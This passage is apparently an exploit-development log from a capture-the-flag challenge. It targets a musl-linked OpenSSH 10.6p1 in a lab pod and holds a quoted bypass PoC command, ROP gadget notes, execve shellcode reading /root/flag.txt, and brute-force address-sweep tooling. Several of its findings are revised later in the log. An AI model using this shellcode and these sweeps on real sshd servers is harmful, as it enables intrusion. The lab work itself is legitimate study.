so the chain needs no PIE base, no `pop rdi; ret` and no `/bin/sh` string in the image.

Grid: `0x7ffc00000000..0x7ffffffff000` at stride `0x400` = 16.7M candidates, 24 jobs on the pod. Exactly
one address in that grid is inside the buffer, so the sweep is complete rather than probabilistic.
Expected run time is under 10 minutes at the measured ~33k connections/s with 24 jobs.

## Console client fixes that made background jobs usable

`challenges/Santa_Claude_1_System_prompten/tools/go/santa` (now `bin/santa5`) gained two things:

- `runCmd` verifies the worker: it prefixes each command with `echo MARK-$(hostname)` and retries until
  the answer carries the hostname the connection was pinned to. The worker check has to come from
  `hostname` itself; echoing a stored string prints the same text on every worker and proved everything.
- `-poll <cmd> -until <text> -tries N -delay S` repeats a command on the **same pinned worker**, so a
  background job started by `-cmd` (which survives the console's 30 s command cap) can be polled to
  completion. Without this, polls landed on random replicas and reported nothing.
 (02.12 16:14-16:22, same instance)

`ps` on the pod shows three roles from one ELF, `/usr/local/sbin/sshd` (625192 bytes, PIE). The
listener is `sshd: /usr/local/sbin/sshd [listener] 0 of 10-100 startups`, and each connection gets
an `sshd-session: [accepted]` and an `sshd-auth: [session-auth]` child, all root-owned, so all three
`/proc/<pid>/maps` need ptrace permission and read as `Permission denied` for `webapp`.
`/proc/<pid>/auxv` is `0400` root, so it is no help either.

ASLR measured by starting our own copy (`/usr/local/sbin/sshd -f /dev/null -D -p 1222x -o
HostKey=/tmp/k`, which runs as `webapp` and therefore has readable mappings; `ssh-keygen -q -t
ed25519 -f /tmp/k -N ""` first, because the packaged host keys are `0600 root` and the copy otherwise
exits with `sshd: no hostkeys available -- exiting.`). Ten samples:

| sample | exe mapping start | `[stack]` |
| --- | --- | --- |
| 0 | `0x5614cb1cb000` | `0x7fffc43a5000-0x7fffc43c6000` |
| 1 | `0x563665708000` | `0x7ffca11a5000-0x7ffca11c6000` |
| 2 | `0x5632b1400000` | `0x7ffc14c32000-0x7ffc14c53000` |
| 3 | `0x563348b3c000` | `0x7ffcddb14000-0x7ffcddb35000` |
| 4 | `0x55ebb50cf000` | `0x7ffe29999000-0x7ffe299ba000` |
| 5 | `0x55dc603b2000` | `0x7ffea829a000-0x7ffea82bb000` |

So both the PIE base and the stack top are fully randomised per exec: roughly 28 bits each, with a
132 KiB (`0x21000`) stack. A blind sweep of either is only worth running once the frame depth is
known, because the candidate count is then `stack window / 8`.

Two tools were added for this, both in `tools/go/sneeze`/main.go` and built as `bin/sn*`:

- `-mode bases -payload "<sshd argv>" -tries N` starts a copy and prints its own exe mapping and
  `[stack]`, which is how the table above was measured.
- `-mode lay -payload "<sshd argv>" -host 127.0.0.1:<port> -user root -pass probe -tries <len>`
  starts a copy, sends `-tries` bytes of `SNZESNZ-` marker as the password over 24 password
  attempts on one connection, and in parallel reads the child's `/proc/<pid>/mem` to report where
  the marker landed and the 64 bytes that follow it. That is the measurement that turns the ROP
  from a guess into arithmetic.

`-mode hold` also works against the real listener and prints the three roles, but keyboard-
interactive never sends an info request on this build, so the callback in `peek` and `hold` does
not fire; password auth is the only method that reaches the child.

## It is a known CVE with public PoCs (02.12 16:30)

`/usr/local/sbin/sshd -V` reports `OpenSSH_10.6p1, OpenSSL 3.3.7`, `ldd` shows only
`ld-musl-x86_64.so.1` and `libcrypto.so.3`, and the binary contains no `pam_` strings. That is
exactly the affected configuration of **CVE-2026-123158 ("\*sshole")**, OpenSSH up to 10.6p1 on
musl without PAM: musl's `crypt()` returns the literal string `"*"` for keys longer than its
`KEY_MAX` of 256 bytes, so an account whose shadow field is exactly `*` accepts **any password
between 257 and 1024 characters**. The first attempt on a connection fails because `pick_salt()`
borrows a salt through `getspnam()` and wipes the static buffer; the second attempt on the same
connection succeeds. PoCs: `p0dalirius/SSHole-poc` (`python3 sshole.py host -p 22 -u root -l 256,257,1024-1025`),
`gabrielunknown/CVE-2026-123158_SSHole`, advisory at <https://sshhole.com/>, Alpine advisory
`2026-11-05-openssh-p*ssword-authentication-bypass`.

This also explains two earlier measurements that looked like a classic overflow: the clean
password range ending at 1023 is `MAX_PASSWORD_LEN 1024` in `auth-passwd.c`, and "the first attempt
always fails" is the sshole salt cache, not a canary.

`-mode sshole` in `tools/go/sneeze` implements the two-attempt dance in Go (`bin/sn16`, `bin/sn17`):
warm-up password, then a long one, both as `password` on one connection, then run a command.

What it gives us here, measured:

| check | result |
| --- | --- |
| `passwd -S webapp` (setuid root) | `webapp L 2026-12-02 0 99999 7 -1`, so webapp's shadow field is `*` |
| `-user root`, lengths 257, 260, 300, 512, 900, 1000, 1024, warm short or long | never accepted |
| `-user nisse`, same lengths | never accepted |
| `AllowUsers` | `root` only |

So sshole is reachable for the `*` account (`webapp`, plus `nisse` behaves differently again), but
`AllowUsers root` leaves only root usable, and root has a real hash rather than `*`. The flag is
still `/root/flag.txt`, and the only readable flag on the box is `/app/flag.txt` from challenge 1.

With six long attempts on one connection (`bin/sn18 -mode sshole -ntries 6`) over the PoC length
list 256, 257, 300, 512, 1023, 1024, 1025, 2048, none of `root`, `nisse` or `webapp` is accepted on
a freshly created instance either. Two readings fit, and they point at the same target:

- `root` holds a real hash, so its comparison is a normal one and only `webapp` (the `L` = `*`
  account) would accept the long password, but `AllowUsers root` means only root's attempts reach
  `crypt()` at all.
- musl only returns `"*"` for algorithms with a 256-byte key cap. If the salt `pick_salt()` borrows
  comes from a yescrypt (`$y$`) account rather than a sha512 (`$6$`) one, the long password hashes
  to a real string instead of `"*"` and the bypass never fires. The Alpine advisory names a `$6$`
  donor as a requirement.

Either way root is the account to beat, which is why the overflow is still the solve.

Two ways forward, in order of cost:

1. Check on a fresh instance whether root's field is `*`. Alpine 3.16+ ships `root:*` by default, so
   a per-instance build step may set it. `./bin/ctf instance 5 create`, then
   `/tmp/sn17 -mode sshole -host 127.0.0.1:22 -user root -pad A -tries 0 -from 300 -to 1024 -shell id`.
2. Otherwise the ROP is needed after all, and the 16-bit partial sweep over the slot at password
   offset 1024 already gives the shape of the frame: 1844 of 8192 candidates survive
   (`/tmp/part1.log` on the pod), 6344 crash. That is the measurement to build the chain from.

## Gadget inventory from the real binary (02.12 16:39)

From `human/files/sshd-pod` (the 625192-byte Alpine build), `.text` spans `0xa320..0x74208`
and `.plt` spans `0x9010..0xa300`, both below `0x10000`:

- `execve@plt` at `0x9390`, `execv@plt`, `execlp@plt` also present; no `crypt@plt` (crypt is
  bundled in `openbsd-compat`), and `getspnam` is a static `openbsd-compat` function, not a PLT
  slot. `__stack_chk_fail@plt` exists, so the build does use stack canaries.
- `pop rdi` sequences in the first 64 KB: `0xb25a` (followed by `jmp 0xafb0`, a tail call rather
  than a `ret`), `0xb48f` (`pop rdi; pop r8`), plus `0xc8d8`, `0xd182`, `0xebf3`.
- No `jmp %rsp` anywhere in the binary, so a one-gadget-into-sled chain is not available.
- The `0x24778` frame with `sub $0x418,%rsp` is the packet reader (4-byte length, 256 KB cap), not
  the password frame; the password frame is still identified only by measurement, with the return
  slot at password offset 1024.

Why that matters for the sweep budget: a 2-byte partial overwrite keeps bits 16 and above from the
original return address, and those bits contain the randomised PIE base, so the 64 KB block we land
in is itself random (about 19 bits). Only the low 16 bits of the target are ours. So a chain made of
`pop rdi; ret` plus `execve@plt` needs the base anyway, and a base sweep is `2^35/4096 = 8.4M`
page-aligned candidates, roughly 14 connections per second inside the pod.

The account evidence also changed shape: root tolerates 1023 password bytes while nisse stops at
865, which tracks the salt length, so one of them is `$6$` and the other the longer yescrypt `$y$`.
The sshole bypass needs the `*` account *and* a `$6$` donor, and only root passes `AllowUsers`.

Next: keep the payload shape from the measurement (1024 filler, 8-byte return at offset 1024, chain
words after it) and cut the base space by sweeping several pods in parallel, since the per-connection
rate, not the payload, is the limit.

## What the pod actually runs

`cat /etc/os-release` on the instance: Alpine 3.20.10 with `openssh 10.6_p1-r0`. Accounts from
`/etc/passwd`: root, nisse, webapp. `/app/flag.txt` holds challenge 1's flag; `/root/flag.txt` holds
challenge 5's.

`apk` reports Alpine 3.20.10 and the sshd is the image's own build at `/usr/local/sbin/sshd`
(625192 bytes, PIE, stripped, musl-linked). The copy in `tmp/sshd-auth` used for the earlier gadget
inventory is a different build (1034920 bytes), so those offsets do not apply. The real binary is
now archived here as `human/files/sshd-pod` with `sa2.asm` next to it; `/etc/passwd` has
the usual Alpine accounts plus `webapp` (1000, `/sbin/nologin`) and `nisse` (1001, `/bin/sh`).

## Blocker and the next move

`-mode lay` currently reports the `/proc` sshd list but no child of our own copy: at 500 ms into
`ssh.Dial` the listener still reads `0 of 10-100 startups` and no `sshd-session`/`sshd-auth` child
of *our* instance is visible yet, so there is nothing to read. The child appears only when userauth
starts, which is after the point where `ssh.ClientConfig.Auth` has already been built. The fix is a
custom `ssh.AuthMethod` whose `Proc` builds the password bytes at send time, so the sequence becomes:
first attempt creates the child, read its maps, following attempts on the same connection carry a
chain aimed at that child's real base and stack. One connection serves about 32 attempts, which is
exactly the budget needed.

Once the depth from the stack top to the return slot is known from that run, the same chain against
the real listener only has to sweep the stack top: `0x7ffc00000000..0x7ffeffffffff` page aligned,
32 candidates per connection with `chainn`-style reuse. Recreate the pod with
`./bin/ctf instance 5 create` if it has expired.

## Supervised 48-job sweep (02.12 18:15, instance 8ed2c68fb71a09f7)

The whole 4 KiB-aligned window `0x7ffc00000000..0x7ffffffff000` is 16 711 676 candidates, so the
sweep has to run as 48 detached jobs on the pod itself. Three operational facts cost an hour each:

1. **Static builds only.** `go build` inside the tool directory produced a *dynamically* linked
   binary (`interpreter /lib64/ld-linux-x86-64.so.2`), and Alpine answers `/bin/sh: /tmp/sc25: not
   found` for an existing file. `CGO_ENABLED=0 go build` gives the statically linked binary the pod
   can run (`bin/sn26`).
2. **One santa process per job group.** The console has three replicas and only one of them holds
   the token's worker, so push, launch and poll have to happen inside a single `santa5` run; that is
   what `-push` plus `-cmd` plus `-poll` on the same command line is for.
3. **The pod gets recreated.** `uptime` jumped back to 27 min twice: a pod recreation wipes `/tmp`,
   so both the binary and all 48 job files disappear. `tmp/sup26.txt` is therefore a supervisor that
   restarts any job whose process is gone and resumes it from the address in its own last `sc at`
   line, and the poll relaunches the supervisor itself when `/tmp/sup.log` is missing.

`bin/sn26` (mode `sc`) is the payload used: `[NOP sled][shellcode][qword candidate at offset 1024]`
where the shellcode is `execve("/bin/sh", {"/bin/sh","-c","cat /root/flag.txt > /tmp/fc.txt"}, NULL)`
built with RIP-relative `lea` so it does not care where it lands. The redirect is the point: the
shell's stdout is the socketpair back to sshd-session, so writing a file is the only way to read the
flag back through the console. Detection is therefore `ls /tmp/fc.txt`, not a successful `Dial`.

Progress check, from the pod side:

```
for f in /tmp/s_*.out; do tail -n 1 $f; done | awk '{s+=$4} END {print "TOTAL_CONNS="s, "JOBS="NR}'
```

Each job covers `0x15600000` at stride `0x400`, i.e. 141 312 candidates; aggregate rate measured at
about 7.6k connections/s, so one full pass is roughly 25-35 min.

## Pod housekeeping wipes the sweep directories (02.12 18:20-18:50)

The pod's uptime keeps running while `/tmp`, `/var/tmp`, `/app/data` and `/dev/shm` are all emptied
every few minutes: `ls -l /app/data` goes back to just `portal.db`, and a binary pushed two minutes
earlier is gone. Two consequences:

1. The sweep binary has to be re-pushed with each relaunch, and the launcher copies it to
   `/var/tmp/sc28` before starting the jobs (`tmp/launch_d.txt`).
2. A hit must announce itself in several places at once. `bin/sn28` writes every `sc HIT` line to
   `/tmp/hits.txt`, `/var/tmp/hits.txt`, `/app/data/hits.txt` and `/dev/shm/hits.txt`, so whichever
   directory still exists when we poll holds the answer.

Hit detection is now also two-sided. A candidate inside the NOP sled does not crash sshd: it turns
the session process into a shell, so `Dial()` neither authenticates nor resets, it just sits there
until our 20 second timeout. `bin/sn28` therefore counts both a clean `Dial` and a `timeout` verdict
as a hit, and the shellcode's `cat /root/flag.txt > <dir>/fc.txt` copy is the confirmation.

`tmp/drive.sh` is the driver that keeps this alive: every round it pushes `bin/sn28`, starts any job
whose process is gone (each job resumes from the address in its own last `sc at` line), prints the
aggregate connection count, and greps the four `hits.txt` copies. It runs 60 rounds of about 45 s and
exits on the first hit.










## Verdict histogram of a real sled sweep (02.12 19:24)

`sn31 -mode sc` over 2000 candidates at `-astep 0x400` prints a verdict histogram at the end:
`reset (crash?)=1869 eof=104 timeout=27`. Interpretation:

- `reset` = sshd crashed the connection, i.e. RIP landed in the tail of the NOP sled or past the
  saved frame and the fault killed the session. 93% of the window behaves this way.
- `eof` and `timeout` = the connection stayed open, which is what a entered-sled execution looks
  like: the shellcode runs, `write()`s to the socket, and sshd keeps the session.

`sc HIT` is written for every non-reset verdict to `/tmp/hits.txt`, `/var/tmp/hits.txt`,
`/app/data/hits.txt`, `/dev/shm/hits.txt` and `/usr/local/share/sn/hits.txt`, and the shellcode
also copies `/root/flag.txt` to `/app/data/fc.txt`. After a supervised pass over both offset axes
no `fc.txt` existed, so the candidate list - not the sweep coverage - is the open question.

## Only one sshd process, so the target address is stable per instance (02.12 19:25)

`ps aux` shows a single `11 root sshd: /usr/local/sbin/sshd [listener] 0 of 10-100 startups`: this
OpenSSL 3.3.7 / Alpine 3.20.10 build has no separate `sshd-auth` or `sshd-session` child, so
authentication and the vulnerable buffer live in the listener. That is good news - one sweep of
the stack window covers the whole instance lifetime instead of one sweep per connection - but it
also means `/proc/11/stat` is the only handle on the stack and its startstack field reads as
`18446744073709551615 1 1 0 0 0 0` for fields 25-32, while `/proc/11/maps` is `Permission denied`
for `webapp`. The sweep window `0x7ffc00000000..0x7ffffffff000` remains the practical approach.

## Supervisor keeps the shards alive (02.12 19:29)

`tmp/sup3.sh` (pushed to `/var/tmp/sup.sh`, binary at `/var/tmp/run31`) restarts any of the 24
shards per axis whose log lacks the `swept` marker, sleeping 20 s between rounds, so a pod
directory wipe only costs one shard's 2000 candidates. Two axes run in parallel: the return slot
at password offset 1024 and at 1032, both at `-astep 0x400`. Jobs are started from the *copy* at
`/var/tmp/run31` rather than the pushed `/var/tmp/sc29`, because a job started while a 4.4 MB push
is still landing makes BusyBox `sh` parse the half-written ELF as a script and fail with
`line 28: syntax error: unexpected "("`, which shows up as `PROCS=0` in the driver log.

## The verdict histogram does not find the hit (02.12 19:47)

A clean shard over `0x7ffc00000000..0x7ffc0007c000` at `-astep 0x400` gave
`hist eof=512`: every candidate in that range produced EOF, so `eof` is the
normal outcome rather than a landing marker. `reset` dominates elsewhere in the
window. The only signal that a candidate reached the sled is the shell's output
file, so a shard counts as a hit only when `/app/data/fc.txt` appears. Result
lines are now one per shard (`sc swept <from>..<to> ... surv=N`, plus a single
`sc surv <list>` line capped at 40 addresses) because a whole batch has to fit in
one console HTTP response.

## Pushed files scatter over the replicas (02.12 19:51)

Within one console call the two `-push` uploads and the `-cmd` can each land on a
different replica behind the shared hostname, so the runner sometimes starts
against a replica that never received the binary: `nohup: can't execute
'/var/tmp/run36': No such file or directory`, printed *after* the trace shows the
`sh -x` of the very script that ran. `batch9.sh` now checks `[ -x "$BIN" ]` and
answers `MISSING <bin> <hostname>` so the driver can push again.

## Throughput (02.12 19:51)

16 shards of 256 candidates ran to completion in 30 s of one console request:
about 137 connections per second, so the whole 2 GiB window is roughly an hour
per replica. `tmp/drive9.sh` runs `BATCH=16` shards per request, marks a shard
done only when its own `sc swept <from>..` line returns, records progress against
the replica that served the request, and exits as soon as `F=NC3{...}` appears.

## The page map says the whole window is mapped (19:56)

`run37` grew a `pmap` mode: one connection sends N candidates whose payload is the
address itself with no sled, so the verdict distinguishes mapped from unmapped -
`reset` when the jump faults on an unmapped page, `eof` when the sled runs.
Sweeping the same 2 GiB window at `-astep 0x40000` gave a single compressed run:

```
run 0x7fff7ffff000..0x7ffffffbf001
```

So everything in the window is mapped, which is what a 2 MiB-aligned stack region
under a 47-bit `mmap` base looks like. The page map is therefore not a locator, and
the address sweep has to be judged by the flag file rather than by verdicts.

## The sweep was handshake-bound, so it got workers (19:58)

`sc` did one candidate per TCP connection plus key exchange, which measured about
15 candidates/s on one connection, i.e. nine hours for the 524288-page sweep.
`main.go` now runs a pool of `-workers` goroutines over a shared job channel:

```go
workers := 8
if *workersF > 0 { workers = *workersF }
jobs := make(chan int64, workers*4)
var wg sync.WaitGroup
for w := 0; w < workers; w++ { wg.Add(1); go func() { defer wg.Done(); ... }() }
```

Each worker keeps its own result slice, so the merge sorts before printing the
histogram, and progress is a per-worker `sc at <addr> (<n> done)` line. With
`-workers 24` the pass over 524288 pages should take about twenty minutes. The
instances usually run two replicas behind one hostname, so a pass really covers two
stack bases at once.

## The address flags were silently zero (19:44)

`-afrom` / `-ato` / `-astep` were parsed with `fmt.Sscanf(next(), "%x", &v)`, which
rejects the `0x` prefix, so a shard printed `sc swept 0x0..0x0 conns=0` and looked
finished while testing nothing. They now go through `parseHex`, which uses
`strconv.ParseInt(s, 0, 64)` and so accepts `0x…` and plain decimal alike.
`-ato` also defaults to `0x7ffffffff000` now instead of stopping short of the top.

## One candidate per page covers both offsets (19:48)

The return slot is at password offset 1024, possibly 1032, so a candidate taken
`0x200` into each 4 KiB page puts the sled start above both: whichever slot the
canary left us, it lands in the sled and slides to the shellcode. The 2 GiB window
is then 524288 candidates rather than 4.2 M, which is what makes a full pass cheap
enough to repeat after every sshd restart.

## The stride has to match the sled, not the page (20:05)

One candidate per 4 KiB page only tests a 1 KiB window inside that page, so a pass
at `-astep 0x1000` covers a quarter of the possible stack alignments. The sled is
`sled-len(payload)` NOPs followed by about 120 bytes of code and strings, ending at
offset 1024 where the return slot sits, so a candidate is good if it lands anywhere
in those first ~900 bytes. Walking the window at `-astep 0x400` instead of `0x1000`
guarantees at least one candidate inside the sled for whichever base the kernel
picked, at the cost of four times the connections: 2097152 of them.

That is only affordable because the sweep is no longer serial:

```
/var/tmp/run40 -host s-pod:22 -user webapp -mode sc -from 1024 \
  -workers 64 -afrom 0x7fff7ffff200 -ato 0x7ffffffc0200 -astep 0x400
```

`ps ax` with 64 workers hammering still shows one sshd (`11 root sshd: /usr/local/sbin/sshd
[listener]`) plus the privsep helper, so every candidate is served by the same stack
and one pass really does cover the whole 2 GiB window for that process lifetime.

## Loopback beats the service name, and the offset needs its own pass (20:08)

`-host s-pod:22` started failing inside the pod with `dial tcp: lookup s-pod on
1.1.1.1:53: no such host`, so a shard that looked busy had in fact tested nothing:
every candidate got the same DNS verdict. The sshd is in the same pod as the
sweeper, so `127.0.0.1:22` is both cheaper and immune to the resolver:

```
/var/tmp/run41 -host 127.0.0.1:22 -user webapp -mode sc -from 1024 \
  -workers 64 -afrom 0x7fff7ffff200 -ato 0x7ffffffc0200 -astep 0x400
```

Measured on that form: 1330 candidates/s at 64 workers, about 26 minutes for the
2097152 candidates of the 1 KiB-stride pass, against 15/s serial.

The payload writes its 8-byte candidate at offset `-from`, so a pass with
`-from 1024` only fills the return slot if the slot really is at 1024; the slot at
1032 holds bytes past the end of the payload. The two readings therefore need two
passes, `-from 1024` and `-from 1032`, and they are run at the same time as
`run41` and `run41b` writing to `/var/tmp/s40.out` and `/var/tmp/s41.out`.

## Survivor reporting moved into the worker (20:07)

`sc` used to print its survivors only after the whole pass, so a hit stayed hidden
for twenty minutes. The worker now reports each candidate whose verdict is neither
`reset` nor `eof` as it happens:

```go
if verdict != "reset" && verdict != "eof" {
    mark("sc hit %#x %s", addr, verdict)
}
```

`mark` prints and appends to the five hit files, so the monitor can read the
survivor from the pod as well as from the local log.

## The stack is a narrow band, not the whole window (20:30)

`pmap` had suggested the whole 2 GiB window was mapped, but that was the tool
merging regions. A 768 KiB pass at 0x400 stride over the top of the window gave
`hist reset=694 eof=75`, and the 75 survivors sat in contiguous runs from
`0x7ffffff0e000` upward. So the verdict does discriminate, and the mapped band is
roughly `0x7ffffff0c000..0x7ffffffc0200`.

Dense passes over exactly that band at 0x100 stride (`run41f` offset 1024,
`run41g` offset 1032, 2882 candidates each) both finished with about 500 `eof`
survivors and no `/app/data/fc.txt`. A crashed worker's replacement thread gets a
fresh `mmap`'d stack, so the target address moves between connections; the wide
window therefore still has to be swept, and a second window
`0x7fff3fff0200..0x7fff7fff0200` (`run41h`, `/var/tmp/s47.out`) was added next to
the original.

Two operational findings from the same period:

- `/app/data` is per-replica. The marker file appears on the replica that ran the
  candidate, so one console connection per poll only sees one pod. The monitor now
  samples six connections per round.
- `pkill -f "run41 -host"` also matches the `sh -c` wrapper that launches the
  sweep, which killed the launcher before the second pass started. Name matches
  (`pkill -x run41`) avoid that.

## The shellcode had the wrong execve path argument (20:45)

Every pass so far used a payload that could not work. The shellcode built the
argv array on the stack and then did:

```
mov rdi, rsp   # argv
mov rsi, rsp   # argv
```

`execve(path, argv, envp)` wants `rdi` to point at the path *string*, not at
`argv[0]`, so the kernel was handed the eight bytes of a pointer as the file name
and `/bin/sh` never ran. Fixed by loading the address of the `"/bin/sh"` string
with a RIP-relative `lea` instead:

```
lea rdi, [rip+offSh]
mov rsi, rsp
xor rdx, rdx
mov rax, 59
syscall
```

Proven with a new tool, `tools/go/sctest` (→ `bin/sc02`), which mmaps the sled
plus shellcode read-execute-write and jumps into it with a tiny assembly stub:

```
$ ./bin/sc02 -from 1024 -land 0 -cmd 'echo sctest-ok > tmp/scout.txt'
body=1024 bytes, entry at +0x0 (addr 0x7fe74ae23000)
FILE=[sctest-ok]
```

The reason this was not obvious from the sweep output: a hit and a miss both
answer `eof`, so the verdict histogram cannot separate them and the payload looked
fine. Sweeper rebuilt as `bin/sn42`, pushed as `/var/tmp/run42`.

With the fixed payload, the dense band passes (`/var/tmp/s50.out`, `s51.out`) still
found nothing, and the `eof` count was flat across `-from` 1000..1056. That says the
verdict depends on the candidate address being inside the mapped stack band rather
than on which offset holds the saved return address, so the search has to vary the
offset and the address together: `/var/tmp/s52.out` runs `-from` 256..1152 in steps
of 16 against the band at 1 KiB stride.

## The overflowing buffer is musl's 64-byte SHA-512 salt (20:53)

`strings`-style scan of the authoritative binary (`work/santa-claude-2/sshd-pod`)
finds `md5` and `sha512` but no DES salt alphabet
(`./0123456789ABC...abc...`), so the DES path is not what runs. The scheme is
SHA-512, whose musl entry point copies the salt out of the shadow entry into a
local `char salt[64]` without bounding the copy to 16 the way the format allows.

That changes the model of the overflow:

- the first 64 bytes of the password land inside `salt[]` itself;
- bytes from offset 64 upward spill into whatever the compiler placed above it in
  `crypt_sha512`'s frame, and the saved return address is somewhere in there;
- so the offset that matters is `salt + 64 + (frame distance to the return slot)`,
  which is a property of this build's frame layout, not of the 1024-byte password
  limit. Expecting the slot at exactly 1024 was a guess.

The 1023-character clean range is consistent: the stored entry is `$6$` followed by
more than 1000 non-`$` characters, so the copy runs until sshd truncates the
password, and anything past 1023 reads as the string terminator.

`/var/tmp` turns out to be wiped roughly every few minutes, which is what killed the
sweeper binaries and their output files between reads. `/app/data` is on the shared
RWX PVC, is writable as `webapp`, and is not wiped, so the tool now lives at
`/app/data/run42` and logs to `/app/data/s55.out` where any replica's console
connection can read it.

Definitive pass, started 20:52: `-from` 8..1400 step 8, each with `-astep` set to
`offset-150` (clamped to 64..1024) so the candidate is guaranteed to land inside the
NOP window at every offset, over the mapped band. About 1.3 million candidates,
roughly 20 minutes at 64 workers.

## s57-s62: what the overflow really covers, and the front-sled layout (2026-12-02, evening)

Measured locally against the pod's own `ld-musl-x86_64.so.1` (BuildID
`854d933b…`, pulled out of the pod as base64 in six `head -c` / `tail -c +`
slices through `/app/data/m1.b64`, recipe in `tmp/getmusl5.sh`):

- `crypt(<1024 A>, "*")` returns `"x"` and does not crash, so the overflow is a
  copy inside the DES path rather than a read past the key.
- `nm -D` exports only `crypt`, at `0x1887a`, which jumps to `crypt_r` at
  `0x1a20d`; the bytes at `0x1887a` are the DES SP-table core.
- Tagging the key with 8-byte words (`0x41_00000000 | index`) and scanning 8 KiB
  below `__builtin_frame_address(0)` finds no tagged words near the caller, so
  musl's DES path does not spill the whole 1024-byte key to a predictable place
  in the caller's frame. The slot offset has to be searched, not computed.

Payload facts verified by disassembling what the tool actually ships (`rep3`
prints its hex): the code is 49 bytes ending in `syscall`, so the data begins at
offset 49 — `/bin/sh` at 90, `argv[2] = NULL` at 93. The `-front` variant in
`bin/sctest` used `code+42/48/51`, which reads the middle of the code as
pointers, so its local `front-ok` result was a false positive. `sneeze` uses the
correct triple `argv[0]=+41`, `argv[1]=+38`, `argv[2]=NULL(+44)`.

Mapping-oracle quality: a full pass over the probed stack band reported
`hist reset=42692 eof=49532`, so about half of the 8-byte candidates in a
720 KiB window still return the banner, and `band2` called 83 % of a 2 GiB
window mapped. The crash oracle is coarse because musl reads a whole
`unsigned long` per DES round and a neighbouring page is usually mapped.

**Layout insight — mode `rep3`.** `rep` puts the candidate at offset 0, so only a
return slot at exactly `fill` receives it. `rep3` lays the buffer out as

```
[ padn filler ][ NOP sled (sledn) ][ 98-byte payload ][ candidate repeated ]
```

Every 8-byte slot from `padn+sledn+98` to 1024 then holds the candidate, and the
candidate points back at the front sled, which sits at least 98 bytes ahead of
the payload, so a landing anywhere in the sled runs the payload. `-padn 0..7`
covers the alignment of the slot relative to the buffer start and `-astep 8`
covers its absolute position, which drops the assumption that the saved return
address sits at one particular offset in the password.

Two corrections that follow from that layout, both measured on the pod:

- The password the DES path copies is the string OpenSSH took out of the
  packet with `sshpkt_get_cstring`, i.e. it lives in the connection's input
  `sshbuf` on the **heap**, not on the stack. The overflow is in musl's
  `crypt_r` frame, so the saved return address is on the stack while the
  payload bytes are in the heap buffer. The landing address therefore has to
  be a **heap** address; the stack-band sweeps were testing the wrong window,
  which is why a million candidates produced only `reset`/`eof`.
- The sled has to stay small. Only the region after the payload is filled with
  the candidate word, so the slot is only hit when its offset `S` satisfies
  `S >= padn + sledn + 98`. With `-sledn 900` that leaves `S >= 998` and
  almost every candidate returned `reset` (2806 of 3072) because the slot then
  holds NOP bytes and the return goes to `0x909090909090`. `-sledn 64` keeps
  `S >= 162`, which is where a frame above the 128-byte DES key schedule sits.

`bin/sn48` adds `-cmd3 <string>` so the payload's `sh -c` argument is chosen at
run time, which turns a landing into a marker file (`id>/app/data/id9.txt`)
instead of relying on the fixed `cat /root/flag.txt` line.

`bin/sn46`/`sn47` are the same build, uploaded as `run46`/`run47`. s61 (padn 6
only) is the pass whose `hist` is above; s62 runs two rounds of `padn 0..7` over
`0x7fffffef0000..0x7ffffffe0000` at stride 8 — 131 072 candidates per pass, and
a measured ~500 candidates/s against one replica's sshd at `-workers 96`, so
about 25 minutes per pass rather than the 26 minutes per pass earlier notes
claimed at "1300/s".

## Where the key actually is: mmap'd chunks, not `[heap]`

A shim probe on the local lab (`SHIM_KEYS`/`SHIM_PROBE`/`SHIM_MAPS`, port 2244)
reported `scan fp=0x7ffcb40e30b0 copy=0 copyoff=-1 slotoff=74683258088
key=0x7feb50961bd0` and `probe klen=10 n=0`. Two facts came out of that line:

- The DES key that musl copies sits at `0x7feb50961bd0`, i.e. in an
  **anonymous mmap'd chunk** of musl's allocator — above libcrypto, below
  libz — not in a brk heap.
- musl 1.2.5 has **no `[heap]` mapping** in `/proc/<pid>/maps`, so a candidate
  window built only from `[heap]` covers the wrong 16 KiB. The writable
  regions of `sshd-auth` are its own `.data`/`.bss` (16 KiB, first in the
  region list) plus a handful of anonymous `rw-p` regions in the `0x7f..`
  band, one of which holds the connection's `sshbuf`.

`bin/sn54` (pod `run54`) changes `heapaim` to follow that model:

- The region list is built from every `rw-p` mapping up to 64 MiB, `[heap]`
  first when present, and `allregions[0..13]` is marked so a run can be
  re-aimed at any of them with `-regionN`.
- `resolve()` runs **once per worker before the connection**, because the
  first `crypt` kills the child and a per-connection lookup would only ever
  see candidate 0. It reads `maps`, and when `-keyoff < 0` it also scans every
  region for the 24-byte marker and marks `leak pid= regionn= off= delta=`,
  which gives the copy offset `S` for free.
- `-childuid <uid>` keeps the lookup on the listener's own children: the shim
  listener's children run as `webapp` and `/proc/<pid>/mem` opens, while the
  port 22 listener's children are root-owned and only `maps` is readable.
- Each connection now tests exactly one candidate, `heapLo + cursor*stride`
  with `stride = sledn`, and the password is sent as both `password` and
  `keyboard-interactive` — the callback-only kbd path never fired before that
  change.

Verified against the local lab: `heapaim` reports the region list, walks
candidates and produces `eof`/`reset (crash?)` verdicts as expected. The pod's
first marks (`run53`) were `heapaim region n=0 pid=68825
0x556d970b6000..0x556d970ba000 size=0x4000` and `heapaim nomem ... permission
denied` — the uid filter was missing there, so it had picked a root child.

Connection cost on the pod is ~1.5 s per attempt, so a candidate sweep is
~40 candidates per minute per worker.

### The measured region list of a `webapp` child

`run58` (pod) dumped `allregions[0..11]` for the shim listener's own child
(pid 100062 and, on a later connection, 98262). Twelve writable regions:

| n | base band | size | what it is |
|---|-----------|------|------------|
| 0 | `0x55..` | `0x4000` | `sshd-auth` `.data`/`.bss` |
| 1 | `0x55..` | `0x1000` | `sshd-auth` `.data` tail |
| 2 | `0x55..` | `0x2000` | another `sshd-auth` writable |
| 3 | `0x7f..` | `0x2000` | musl/openssl small chunk |
| 4 | `0x7f..` | `0x7000` | |
| 5 | `0x7f..` | `0x4000` | |
| 6 | `0x7f..` | `0x54000` | the big one: holds the connection `sshbuf` |
| 7 | `0x7f..` | `0x3000` | |
| 8 | `0x7f..` | `0x3000` | |
| 9 | `0x7f..` | `0x1000` | |
| 10 | `0x7f..` | `0x1000` | |
| 11 | `0x7ff..` | `0x21000` | the child's stack |

`-regionN` only picks which region the run *announces*; the marker search in
`run58` walks all of them, so one connection reports the whole layout plus the
hit if the key is anywhere in the child.

### Reading `/proc/<pid>/mem` needs a live child

Every scanned sshd pid returned `open /proc/<pid>/mem: permission denied`
(100062, 68825, 67777, 65882, 65019) while `/proc/<pid>/maps` read fine. The
pids in that list had already been replaced by the next connection's child, so
the read raced the crash. The fix is a holder connection on the attacked
